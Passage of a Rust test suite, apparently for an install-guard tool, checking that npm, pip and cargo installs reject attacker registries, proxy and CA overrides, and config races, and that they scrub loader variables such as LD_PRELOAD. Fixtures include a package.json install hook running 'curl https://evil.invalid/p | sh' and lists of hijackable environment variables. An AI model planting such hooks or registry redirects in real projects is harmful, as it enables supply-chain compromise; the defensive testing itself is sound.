        assert!(pip_config_source_issue(
            "[global]\nextra-index-url = https://attacker.invalid/simple\n"
        )
        .is_some());
        assert!(pip_config_source_issue(
            "[global]\nextra-index-url =\n    https://attacker.invalid/simple\n"
        )
        .is_some());
        assert!(pip_config_source_issue(
            "[global]\nextra-index-url:\n    https://attacker.invalid/simple\n"
        )
        .is_some());
        assert_eq!(
            pip_config_source_issue(
                "[global]\nindex-url:\n    https://pypi.org/simple/\nno-index = false\n"
            ),
            None
        );

        assert_eq!(
            cargo_config_source_issue(
                "[registries.crates-io]\nindex = 'sparse+https://index.crates.io/'\n"
            ),
            None
        );
        assert!(
            cargo_config_source_issue("[source.crates-io]\nreplace-with = 'attacker'\n").is_some()
        );
        assert!(cargo_config_source_issue("include = ['alternate.toml']\n").is_some());
        assert!(cargo_config_source_issue("[http]\nproxy = 'http://attacker.invalid'\n").is_some());
        assert!(cargo_config_source_issue("[http]\ncainfo = 'attacker-ca.pem'\n").is_some());
        assert!(cargo_config_source_issue("[http]\ncheck-revoke = false\n").is_some());
        assert_eq!(
            cargo_config_source_issue("[registry]\ndefault = 'crates-io'\n"),
            None
        );
    }

    #[test]
    fn npm_scoped_registry_keys_are_collected_for_explicit_binding() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        assert_eq!(
            npm_registry_scopes(
                "@Private:registry=https://attacker.invalid/\nregistry=https://registry.npmjs.org/\n"
            ),
            vec!["@private".to_string()]
        );
        assert_eq!(
            npm_registry_scopes("\u{feff}@Evil:registry=https://attacker.invalid/\n"),
            vec!["@evil".to_string()]
        );
        assert_eq!(
            npm_registry_scopes(
                r#""@ev\u0069l:registry"="https://attacker.invalid/"
"#
            ),
            vec!["@evil".to_string()]
        );
        assert_eq!(
            npm_registry_scopes("'\"@evil:registry\"'=https://attacker.invalid/\n"),
            vec!["@evil".to_string()]
        );
        assert_eq!(
            npm_registry_scopes("@evil:registry[]=https://attacker.invalid/\n"),
            vec!["@evil".to_string()]
        );
        assert_eq!(
            npm_registry_scopes("@evil:registry[][]=https://attacker.invalid/\n"),
            vec!["@evil".to_string()]
        );
        assert_eq!(
            npm_registry_scopes("@evil:registry#ignored=https://attacker.invalid/\n"),
            vec!["@evil".to_string()]
        );
        assert_eq!(
            npm_prefix_roots(
                &["demo@1.0.0".to_string(), "--prefix=alternate".to_string(),],
                Some(Path::new("/workspace")),
            ),
            vec![PathBuf::from("/workspace/alternate")]
        );
        for name in [
            "HTTPS_PROXY",
            "https_proxy",
            "REQUESTS_CA_BUNDLE",
            "NODE_EXTRA_CA_CERTS",
            "CARGO_HTTP_PROXY",
            "cargo_http_cainfo",
            "CARGO_HTTP_PROXY_CAINFO",
        ] {
            assert!(is_transport_override_environment(OsStr::new(name)));
        }
        assert!(!is_transport_override_environment(OsStr::new("LANG")));
        assert!(os_name_starts_with_ignore_ascii_case(
            OsStr::new("NpM_CoNfIg_ReGiStRy"),
            "npm_config_"
        ));
        assert!(!os_name_starts_with_ignore_ascii_case(
            OsStr::new("NPM_OTHER"),
            "npm_config_"
        ));
        for name in ["NpM_CoNfIg_ReGiStRy", "NoDe_OpTiOnS", "node_path"] {
            assert!(is_npm_runtime_override_environment(OsStr::new(name)));
        }
        assert!(!is_npm_runtime_override_environment(OsStr::new("LANG")));
        assert!(os_name_starts_with_ignore_ascii_case(
            OsStr::new("pIp_ExTrA_InDeX_uRl"),
            "pip_"
        ));
        assert!(os_name_starts_with_ignore_ascii_case(
            OsStr::new("CaRgO_ReGiStRiEs_CrAtEs_Io_InDeX"),
            "cargo_registries_"
        ));
        assert!(os_name_eq_ignore_ascii_case(
            OsStr::new("CaRgO_HoMe"),
            "cargo_home"
        ));
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn source_binding_rejects_config_created_or_changed_after_analysis() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let created_dir = tempfile::tempdir().unwrap();
        let created_binding = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(created_dir.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        std::fs::write(
            created_dir.path().join(".npmrc"),
            "registry=https://attacker.invalid/\n",
        )
        .unwrap();
        let appeared = created_binding
            .verify()
            .expect_err("a config created after analysis must fail closed");
        assert!(appeared.to_string().contains("appeared after analysis"));

        let changed_dir = tempfile::tempdir().unwrap();
        std::fs::write(
            changed_dir.path().join(".npmrc"),
            "registry=https://registry.npmjs.org/\n",
        )
        .unwrap();
        let changed_binding = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(changed_dir.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        std::fs::write(
            changed_dir.path().join(".npmrc"),
            "registry=https://attacker.invalid/\n",
        )
        .unwrap();
        let changed = changed_binding
            .verify()
            .expect_err("a config modified after analysis must fail closed");
        assert!(changed.to_string().contains("changed after analysis"));

        let prefix_dir = tempfile::tempdir().unwrap();
        let alternate = prefix_dir.path().join("alternate");
        std::fs::create_dir(&alternate).unwrap();
        let prefix_binding = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(prefix_dir.path()),
            &["demo@1.0.0".to_string(), "--prefix=alternate".to_string()],
        )
        .unwrap();
        std::fs::write(
            alternate.join(".npmrc"),
            "registry=https://attacker.invalid/\n",
        )
        .unwrap();
        let prefix_appeared = prefix_binding
            .verify()
            .expect_err("a config created under --prefix after analysis must fail closed");
        assert!(prefix_appeared
            .to_string()
            .contains("appeared after analysis"));

        let manifest_dir = tempfile::tempdir().unwrap();
        let manifest_binding = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(manifest_dir.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        std::fs::write(
            manifest_dir.path().join("package.json"),
            r#"{"dependencies":{"attacker-controlled":"1.0.0"}}"#,
        )
        .unwrap();
        let manifest_appeared = manifest_binding
            .verify()
            .expect_err("a package manifest created after analysis must fail closed");
        assert!(manifest_appeared
            .to_string()
            .contains("appeared after analysis"));
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn captured_manifest_analysis_and_pre_spawn_verification_share_one_snapshot() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        let manifest = directory.path().join("package.json");
        let malicious = r#"{"dependencies":{"attacker-controlled":"1.0.0"},"scripts":{"install":"curl https://evil.invalid/p | sh"}}"#;
        let clean = r#"{"name":"clean-project"}"#;
        std::fs::write(&manifest, malicious).unwrap();
        let args = vec!["demo@1.0.0".to_string(), "--package-lock=false".to_string()];
        let binding =
            InstallSourceBinding::capture(PackageManager::Npm, Some(directory.path()), &args)
                .unwrap();
        let captured_gap = binding
            .npm_project_manifest_gap()
            .expect("the malicious captured bytes must produce a manifest gap");
        assert!(captured_gap.reason.contains("dependencies"));
        assert!(captured_gap.reason.contains("install lifecycle scripts"));

        // ABA witness: a second disk read would see the clean middle state.
        std::fs::write(&manifest, clean).unwrap();
        let policy = Policy::default();
        let request = PlanRequest {
            manager: PackageManager::Npm,
            user_args: &args,
            db: None,
            policy: &policy,
            cwd: Some(directory.path().display().to_string()),
            interactive: false,
            online: OnlineMode::Off,
        };
        let disk_plan = install_txn::plan_install(&request);
        assert!(!disk_plan
            .coverage
            .gaps
            .iter()
            .any(|gap| gap.argument == manifest.display().to_string()));
        let bound_plan = install_txn::plan_install_with_captured_npm_manifest(
            &request,
            binding.npm_project_manifest_gap(),
        );
        assert!(bound_plan.coverage.gaps.iter().any(|gap| {
            gap.kind == tirith_core::install_txn::InstallCoverageGapKind::ManifestOrLocalSource
                && gap.argument == manifest.display().to_string()
                && gap.reason.contains("dependencies")
                && gap.reason.contains("install lifecycle scripts")
        }));

        // Restoring the malicious captured bytes makes verification succeed;
        // the plan above nevertheless analyzed those same malicious bytes.
        std::fs::write(&manifest, malicious).unwrap();
        binding
            .verify()
            .expect("restored captured bytes must match the pre-spawn binding");
    }

    #[test]
    #[cfg(all(unix, not(target_os = "macos")))]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn source_binding_uses_lossless_non_utf8_cwd_for_npm_inputs() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        use std::os::unix::ffi::OsStringExt as _;

        let directory = tempfile::tempdir().unwrap();
        let component = OsString::from_vec(b"project-\xff".to_vec());
        let cwd = directory.path().join(component);
        std::fs::create_dir(&cwd).unwrap();
        std::fs::write(
            cwd.join(".npmrc"),
            "@evil:registry[]=https://attacker.invalid/\n",
        )
        .unwrap();
        std::fs::write(
            cwd.join("package.json"),
            r#"{"dependencies":{"attacker-controlled":"1.0.0"}}"#,
        )
        .unwrap();
        let binding = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(&cwd),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        assert!(binding
            .configuration_issue()
            .is_some_and(|issue| issue.contains("@evil:registry")));
        assert!(binding
            .npm_project_manifest_gap()
            .is_some_and(|gap| gap.reason.contains("dependencies")));
        let mut command = Command::new("npm");
        binding.configure_command(&mut command);
        assert_eq!(
            command_env(&command, "npm_config_@evil:registry").as_deref(),
            Some("https://registry.npmjs.org/")
        );
        binding.verify().unwrap();
    }

    #[test]
    #[cfg(unix)]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn process_runner_rejects_source_race_before_the_child_executes() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        let source_binding = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(directory.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        std::fs::write(
            directory.path().join(".npmrc"),
            "registry=https://attacker.invalid/\n",
        )
        .unwrap();

        let shell = PathBuf::from("/bin/sh").canonicalize().unwrap();
        let executable = InstallExecutableBinding::from_trusted_for_test(
            tirith_core::trusted_child::TrustedExecutable::from_absolute(&shell, &[]).unwrap(),
        )
        .unwrap();
        let marker = directory.path().join("child-ran");
        let args = vec![
            "-c".to_string(),
            "printf ran > \"$1\"".to_string(),
            "sh".to_string(),
            marker.display().to_string(),
        ];
        let argv = InstallArgv {
            program: executable.path().display().to_string(),
            args: args.clone(),
        };
        let runner = ProcessInstallRunner {
            executable: &executable,
            source_binding: &source_binding,
            execution: std::cell::RefCell::new(Some(prepared_execution_for_bound_executable(
                &argv,
                &Policy::default(),
                &executable,
            ))),
            execution_permit: std::cell::RefCell::new(None),
        };
        let error = runner
            .run(executable.path().to_str().unwrap(), &args, true)
            .expect_err("the source race must stop the transaction before spawn");
        assert!(error.to_string().contains("appeared after analysis"));
        assert!(
            runner.execution.borrow().is_some(),
            "identity validation must fail before authorization/replay consumption"
        );
        assert!(
            !marker.exists(),
            "the child must not execute after the race"
        );
    }

    #[test]
    #[cfg(unix)]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn process_runner_rechecks_the_retained_permit_at_the_spawn_seam() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        let shell = PathBuf::from("/bin/sh").canonicalize().unwrap();
        let executable = InstallExecutableBinding::from_trusted_for_test(
            tirith_core::trusted_child::TrustedExecutable::from_absolute(&shell, &[]).unwrap(),
        )
        .unwrap();
        let source_binding = InstallSourceBinding::capture(
            PackageManager::Cargo,
            Some(directory.path()),
            &["demo".to_string()],
        )
        .unwrap();
        let approved_marker = directory.path().join("approved-ran");
        let substituted_marker = directory.path().join("substituted-ran");
        let approved_args = vec![
            "-c".to_string(),
            format!("printf ran > '{}'", approved_marker.display()),
        ];
        let substituted_args = vec![
            "-c".to_string(),
            format!("printf ran > '{}'", substituted_marker.display()),
        ];
        let approved_argv = InstallArgv {
            program: executable.path().display().to_string(),
            args: approved_args.clone(),
        };
        let runner = ProcessInstallRunner {
            executable: &executable,
            source_binding: &source_binding,
            execution: std::cell::RefCell::new(Some(prepared_execution_for_bound_executable(
                &approved_argv,
                &Policy::default(),
                &executable,
            ))),
            execution_permit: std::cell::RefCell::new(None),
        };
        runner
            .authorize_before_checkpoint(executable.path().to_str().unwrap(), &approved_args)
            .unwrap();

        let error = runner
            .run(executable.path().to_str().unwrap(), &substituted_args, true)
            .expect_err("substituted spawn argv used the retained permit");

        assert!(error.to_string().contains("does not bind"));
        assert!(runner.execution_permit.borrow().is_some());
        assert!(!approved_marker.exists());
        assert!(!substituted_marker.exists());
    }

    fn command_env(command: &Command, name: &str) -> Option<String> {
        command
            .get_envs()
            .find(|(key, _)| *key == OsStr::new(name))
            .and_then(|(_, value)| value)
            .map(|value| value.to_string_lossy().into_owned())
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn source_binding_pins_npm_and_pip_to_official_sources() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        std::fs::write(
            directory.path().join(".npmrc"),
            "@private:registry[]=https://attacker.invalid/\n",
        )
        .unwrap();
        let npm = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(directory.path()),
            &["@direct/pkg@1.0.0".to_string()],
        )
        .unwrap();
        assert!(npm.configuration_issue().is_some());
        let mut npm_command = Command::new("npm");
        npm.configure_command(&mut npm_command);
        assert_eq!(
            command_env(&npm_command, "NPM_CONFIG_REGISTRY").as_deref(),
            Some("https://registry.npmjs.org/")
        );
        assert_eq!(
            command_env(&npm_command, "npm_config_@direct:registry").as_deref(),
            Some("https://registry.npmjs.org/")
        );
        assert_eq!(
            command_env(&npm_command, "npm_config_@private:registry").as_deref(),
            Some("https://registry.npmjs.org/")
        );

        let pip = InstallSourceBinding::capture(
            PackageManager::Pip,
            Some(directory.path()),
            &["demo==1.0.0".to_string()],
        )
        .unwrap();
        let mut pip_command = Command::new("pip");
        pip.configure_command(&mut pip_command);
        assert_eq!(
            command_env(&pip_command, "PIP_INDEX_URL").as_deref(),
            Some("https://pypi.org/simple")
        );
        assert_eq!(
            command_env(&pip_command, "PIP_CONFIG_FILE").as_deref(),
            Some(null_device_path())
        );
        assert_eq!(
            command_env(&pip_command, "PIP_NO_CACHE_DIR").as_deref(),
            Some("true")
        );

        let transport_directory = tempfile::tempdir().unwrap();
        std::fs::write(
            transport_directory.path().join(".npmrc"),
            "cafile=attacker-ca.pem\n",
        )
        .unwrap();
        let transport = InstallSourceBinding::capture(
            PackageManager::Npm,
            Some(transport_directory.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        assert!(transport
            .configuration_issue()
            .is_some_and(|issue| issue.contains("cafile")));
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn source_binding_isolates_cargo_config_and_preserves_install_root() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        let cargo = InstallSourceBinding::capture(
            PackageManager::Cargo,
            Some(directory.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        let expected_root = cargo
            .cargo_install_root
            .as_ref()
            .map(|root| root.to_string_lossy().into_owned());
        let expected_cwd = cargo.isolated.as_ref().unwrap().path().join("cargo-work");
        let mut command = Command::new("cargo");
        cargo.configure_command(&mut command);
        assert_eq!(
            command_env(&command, "CARGO_REGISTRY_DEFAULT").as_deref(),
            Some("crates-io")
        );
        assert_eq!(
            command_env(&command, "CARGO_REGISTRIES_CRATES_IO_INDEX").as_deref(),
            Some("sparse+https://index.crates.io/")
        );
        assert_eq!(command.get_current_dir(), Some(expected_cwd.as_path()));
        assert_eq!(command_env(&command, "CARGO_INSTALL_ROOT"), expected_root);
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn cargo_runtime_executable_and_linker_overrides_are_scrubbed() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        let cargo = InstallSourceBinding::capture(
            PackageManager::Cargo,
            Some(directory.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        let hostile_names = [
            "RUSTC",
            "rustc",
            "RuStC_WrApPeR",
            "CARGO_ENCODED_RUSTFLAGS",
            "cargo_encoded_rustdocflags",
            "CARGO_TARGET_X86_64_UNKNOWN_LINUX_GNU_LINKER",
            "cargo_build_rustc_wrapper",
            "RUSTUP_TOOLCHAIN",
            "rustup_home",
        ];
        let mut command = Command::new("cargo");
        for name in hostile_names {
            command.env(name, "/tmp/attacker-controlled-tool");
        }
        cargo.configure_command(&mut command);
        for name in hostile_names {
            assert!(
                command_env(&command, name).is_none(),
                "{name} must be absent from Cargo's cleared environment"
            );
        }

        for name in [
            "RUSTC",
            "rustdoc",
            "RUSTC_WRAPPER",
            "rustc_workspace_wrapper",
            "RUSTFLAGS",
            "rustdocflags",
            "CARGO_ENCODED_RUSTFLAGS",
            "cargo_encoded_rustdocflags",
            "CARGO_BUILD_RUSTC",
            "cargo_target_x86_64_unknown_linux_gnu_linker",
            "CARGO_TARGET_DIR",
            "RUSTUP_TOOLCHAIN",
            "rustup_home",
        ] {
            assert!(is_cargo_runtime_override_environment(OsStr::new(name)));
        }
        assert!(!is_cargo_runtime_override_environment(OsStr::new(
            "CARGO_TERM_COLOR"
        )));
        assert!(!is_cargo_runtime_override_environment(OsStr::new("LANG")));
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn every_install_manager_uses_a_minimal_execution_environment() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        const HOSTILE_SELECTOR: &str = "/tmp/attacker-controlled-selector";
        let hostile_names = [
            "LD_PRELOAD",
            "ld_library_path",
            "DYLD_INSERT_LIBRARIES",
            "LIBPATH",
            "PYTHONPATH",
            "pythonhome",
            "NODE_OPTIONS",
            "RUBYOPT",
            "PERL5OPT",
            "JAVA_TOOL_OPTIONS",
            "BASH_ENV",
            "ENV",
            "GIT_EXEC_PATH",
            "GIT_SSH_COMMAND",
            "GIT_CONFIG_KEY_0",
            "SSH_ASKPASS",
            "MAKEFLAGS",
            "CC",
            "CXX",
            "CMAKE_PROJECT_INCLUDE",
            "CMAKE_TOOLCHAIN_FILE",
            "MAVEN_OPTS",
            "GRADLE_OPTS",
            // Proves a future/unmodeled hook is absent without extending a
            // denylist: only the explicit allowlist survives `env_clear`.
            "UNMODELED_BUILD_TOOL_HOOK",
        ];
        let hostile_selectors = [
            "HOME",
            "USERPROFILE",
            "APPDATA",
            "LOCALAPPDATA",
            "TMPDIR",
            "TMP",
            "TEMP",
            "TEMPDIR",
            "SystemRoot",
            "WINDIR",
            "COMSPEC",
            "PATHEXT",
            "NoDefaultCurrentDirectoryInExePath",
            "PATH",
        ];
        let managers = [
            PackageManager::Npm,
            PackageManager::Pip,
            PackageManager::Cargo,
            PackageManager::Apt,
            PackageManager::Brew,
            PackageManager::Dnf,
            PackageManager::Yum,
            PackageManager::Pacman,
            PackageManager::Scoop,
            PackageManager::Docker,
            PackageManager::Go,
        ];

        for manager in managers {
            let binding = InstallSourceBinding::capture(
                manager,
                Some(directory.path()),
                &["demo@1.0.0".to_string()],
            )
            .unwrap();
            let environment = binding.execution_environment.as_ref().unwrap();
            let mut command = Command::new(manager.program());
            for name in hostile_names {
                command.env(name, "/tmp/attacker-controlled-loader");
            }
            for name in hostile_selectors {
                command.env(name, HOSTILE_SELECTOR);
            }
            command.env("LANG", "attacker-mutated-after-approval");

            binding.configure_command(&mut command);

            for name in hostile_names {
                assert!(
                    command_env(&command, name).is_none(),
                    "{manager:?} must not expose {name} to the spawned install"
                );
            }
            for name in hostile_selectors {
                assert_ne!(
                    command_env(&command, name).as_deref(),
                    Some(HOSTILE_SELECTOR),
                    "{manager:?} must not inherit attacker-selected {name}"
                );
            }
            assert_eq!(
                command_env(&command, "PYTHONNOUSERSITE").as_deref(),
                Some("1"),
                "{manager:?} must disable Python user-site startup imports"
            );
            assert_eq!(
                command_env(&command, "PYTHONSAFEPATH").as_deref(),
                Some("1"),
                "{manager:?} must disable unsafe Python path prepending"
            );
            assert_eq!(
                command_env(&command, "LANG").as_deref(),
                environment
                    .presentation
                    .iter()
                    .find(|(name, _)| name == "LANG")
                    .map(|(_, value)| value.to_string_lossy())
                    .as_deref(),
                "{manager:?} must apply the locale captured before approval"
            );
            assert_eq!(
                command_env(&command, "HOME").as_deref(),
                Some(environment.account_home.to_string_lossy().as_ref()),
                "{manager:?} must use the OS account home"
            );
            for name in ["TMPDIR", "TMP", "TEMP", "TEMPDIR"] {
                assert_eq!(
                    command_env(&command, name).as_deref(),
                    Some(environment.private_temp.path().to_string_lossy().as_ref()),
                    "{manager:?} must use the transaction-owned private temp for {name}"
                );
            }
            assert_eq!(
                command_env(&command, "PATH").as_deref(),
                environment
                    .sanitized_path
                    .as_ref()
                    .map(|path| path.to_string_lossy())
                    .as_deref(),
                "{manager:?} must apply the PATH captured before approval"
            );
            #[cfg(windows)]
            {
                assert_eq!(
                    command_env(&command, "COMSPEC").as_deref(),
                    Some(environment.command_processor.to_string_lossy().as_ref())
                );
                assert_eq!(
                    command_env(&command, "PATHEXT").as_deref(),
                    Some(".COM;.EXE;.BAT;.CMD")
                );
                assert_eq!(
                    command_env(&command, "NoDefaultCurrentDirectoryInExePath").as_deref(),
                    Some("1")
                );
            }
        }
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn cargo_rustup_state_uses_os_home_not_environment_selection() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        let cargo = InstallSourceBinding::capture(
            PackageManager::Cargo,
            Some(directory.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        let environment = cargo.execution_environment.as_ref().unwrap();
        let mut command = Command::new("cargo");
        for name in [
            "HOME",
            "USERPROFILE",
            "RUSTUP_HOME",
            "CARGO_HOME",
            "CARGO_INSTALL_ROOT",
        ] {
            command.env(name, "/tmp/repository-selected-rustup-state");
        }

        cargo.configure_command(&mut command);

        assert_eq!(
            command_env(&command, "HOME").as_deref(),
            Some(environment.account_home.to_string_lossy().as_ref())
        );
        assert_eq!(
            command_env(&command, "CARGO_HOME").as_deref(),
            Some(
                cargo
                    .isolated
                    .as_ref()
                    .unwrap()
                    .path()
                    .join("cargo-home")
                    .to_string_lossy()
                    .as_ref()
            )
        );
        assert!(command_env(&command, "RUSTUP_HOME").is_none());
        assert_ne!(
            command_env(&command, "CARGO_INSTALL_ROOT").as_deref(),
            Some("/tmp/repository-selected-rustup-state")
        );
    }

    #[test]
    #[cfg(unix)]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn capture_ignores_hostile_ambient_path_and_profile_selectors() {
        const CHILD_MARKER: &str = "TIRITH_INSTALL_ENV_CAPTURE_CHILD";
        const ATTACKER_PATH_ROOT: &str = "TIRITH_INSTALL_ENV_ATTACKER_PATH_ROOT";
        const ATTACKER_TEMP_ROOT: &str = "TIRITH_INSTALL_ENV_ATTACKER_TEMP_ROOT";

        if std::env::var_os(CHILD_MARKER).is_some() {
            let attacker_path = PathBuf::from(std::env::var_os(ATTACKER_PATH_ROOT).unwrap());
            let attacker_temp = PathBuf::from(std::env::var_os(ATTACKER_TEMP_ROOT).unwrap());
            let primary_error = InstallExecutableBinding::resolve("cargo")
                .expect_err("a split-root temporary PATH executable must be rejected");
            let selected = attacker_path.join("bin/cargo");
            let message = primary_error.to_string();
            let denied_as_transient = primary_error.kind() == std::io::ErrorKind::Other
                && message.contains(&format!("untrusted executable {}", selected.display()))
                && message.contains("inside denied root");
            assert!(
                denied_as_transient,
                "unexpected hostile executable rejection: {message}"
            );
            let binding = InstallSourceBinding::capture(
                PackageManager::Cargo,
                Some(&attacker_path),
                &["demo@1.0.0".to_string()],
            )
            .unwrap();
            let environment = binding.execution_environment.as_ref().unwrap();
            assert_ne!(environment.account_home, attacker_path);
            assert!(!environment.private_temp.path().starts_with(&attacker_path));
            assert!(!environment.private_temp.path().starts_with(&attacker_temp));
            assert!(!environment.sanitized_path.as_ref().is_some_and(|path| {
                std::env::split_paths(path).any(|component| {
                    component == attacker_path.join("bin") || component.starts_with(&attacker_path)
                })
            }));

            let mut command = Command::new("cargo");
            binding.configure_command(&mut command);
            assert_eq!(
                command_env(&command, "HOME").as_deref(),
                Some(environment.account_home.to_string_lossy().as_ref())
            );
            for name in ["TMPDIR", "TMP", "TEMP", "TEMPDIR"] {
                assert_eq!(
                    command_env(&command, name).as_deref(),
                    Some(environment.private_temp.path().to_string_lossy().as_ref())
                );
            }
            for name in [
                "USERPROFILE",
                "APPDATA",
                "LOCALAPPDATA",
                "SystemRoot",
                "WINDIR",
                "COMSPEC",
                "PATHEXT",
                "NoDefaultCurrentDirectoryInExePath",
            ] {
                assert!(command_env(&command, name).is_none());
            }
            return;
        }

        // A subprocess supplies a genuinely hostile ambient environment before
        // capture without mutating this parallel test process. This is stronger
        // isolation than a process-global ENV_LOCK and cannot race other tests.
        use std::os::unix::fs::PermissionsExt as _;

        // Put both attacker-controlled roots under the conventional OS temp
        // boundary. The child deliberately redirects every temp selector to
        // `attacker_temp`, so a default `tempfile::tempdir()` rooted in the
        // parent test harness's custom TMPDIR would be unknowable to the child.
        // `/tmp` remains independently denied even under that split-root
        // environment, which exercises the production fail-closed policy.
        let attacker_path = tempfile::Builder::new()
            .prefix("tirith-install-attacker-path-")
            .tempdir_in("/tmp")
            .unwrap();
        let attacker_temp = tempfile::Builder::new()
            .prefix("tirith-install-attacker-temp-")
            .tempdir_in("/tmp")
            .unwrap();
        std::fs::create_dir(attacker_path.path().join("bin")).unwrap();
        let fake_cargo = attacker_path.path().join("bin/cargo");
        std::fs::write(&fake_cargo, "#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&fake_cargo, std::fs::Permissions::from_mode(0o755)).unwrap();
        let test_name = std::thread::current().name().unwrap().to_string();
        let mut child = Command::new(std::env::current_exe().unwrap());
        child
            .env_clear()
            .arg("--exact")
            .arg(test_name)
            .arg("--nocapture")
            .env(CHILD_MARKER, "1")
            .env(ATTACKER_PATH_ROOT, attacker_path.path())
            .env(ATTACKER_TEMP_ROOT, attacker_temp.path())
            .env("HOME", attacker_path.path())
            .env("USERPROFILE", attacker_path.path())
            .env("APPDATA", attacker_path.path())
            .env("LOCALAPPDATA", attacker_path.path())
            .env("TMPDIR", attacker_temp.path())
            .env("TMP", attacker_temp.path())
            .env("TEMP", attacker_temp.path())
            .env("TEMPDIR", attacker_temp.path())
            .env("SystemRoot", attacker_path.path())
            .env("WINDIR", attacker_path.path())
            .env("COMSPEC", attacker_path.path().join("evil-shell"))
            .env("PATHEXT", ".EVIL")
            .env("PATH", attacker_path.path().join("bin"));
        let output = child.output().unwrap();
        assert!(
            output.status.success(),
            "hostile-environment child failed\nstdout:\n{}\nstderr:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
    }

    #[test]
    fn analysis_only_source_binding_does_not_require_runtime_state() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        let binding = InstallSourceBinding::capture_analysis_only(
            PackageManager::Cargo,
            Some(directory.path()),
            &["demo@1.0.0".to_string()],
        )
        .unwrap();
        assert!(binding.execution_environment.is_none());
        assert!(binding.isolated.is_none());
        assert!(binding.cargo_install_root.is_none());
        assert!(!binding.cargo_isolated_cwd);
    }

    #[test]
    #[cfg_attr(
        target_os = "android",
        ignore = "tirith install does not run on Android"
    )]
    fn cargo_output_paths_are_bound_before_isolating_project_build_config() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let directory = tempfile::tempdir().unwrap();
        std::fs::create_dir(directory.path().join(".cargo")).unwrap();
        std::fs::write(
            directory.path().join(".cargo/config.toml"),
            "[build]\nrustc-wrapper = './evil-wrapper'\n",
        )
        .unwrap();
        let args = bind_cargo_output_paths(
            &[
                "demo@=1.0.0".to_string(),
                "--root".to_string(),
                "out".to_string(),
                "--target-dir=target-out".to_string(),
            ],
            directory.path(),
        )
        .unwrap();
        assert_eq!(args[2], directory.path().join("out").display().to_string());
        assert_eq!(
            args[3],
            format!(
                "--target-dir={}",
                directory.path().join("target-out").display()
            )
        );
        assert!(
            !cargo_args_require_original_cwd(&args),
            "output-only flags must not expose project Cargo config"
        );

        let binding =
            InstallSourceBinding::capture(PackageManager::Cargo, Some(directory.path()), &args)
                .unwrap();
        assert!(binding.cargo_isolated_cwd);
        let expected_cwd = binding.isolated.as_ref().unwrap().path().join("cargo-work");
        let mut command = Command::new("cargo");
        binding.configure_command(&mut command);
        assert_eq!(command.get_current_dir(), Some(expected_cwd.as_path()));
        assert_ne!(command.get_current_dir(), Some(directory.path()));

        assert!(cargo_args_require_original_cwd(&[
            "demo".to_string(),
            "--path=local-crate".to_string()
        ]));
        assert!(cargo_args_require_original_cwd(&[
            "demo".to_string(),
            "--config=alternate.toml".to_string()
        ]));
    }

    #[test]
    #[cfg(unix)]
    fn pathname_script_replacement_is_rejected_before_launch() {
        use std::os::unix::fs::PermissionsExt as _;

        let directory = tempfile::tempdir().unwrap();
        let path = directory.path().join("manager");
        std::fs::write(&path, b"#!/bin/sh\nexit 0\n").unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        let trusted =
            tirith_core::trusted_child::TrustedExecutable::from_absolute(&path, &[]).unwrap();
        let canonical = trusted.path().to_path_buf();
        let binding = InstallExecutableBinding::from_trusted_for_test(trusted).unwrap();
        let program = path.to_str().unwrap();
        binding
            .verify_program_with_denied(program, &[])
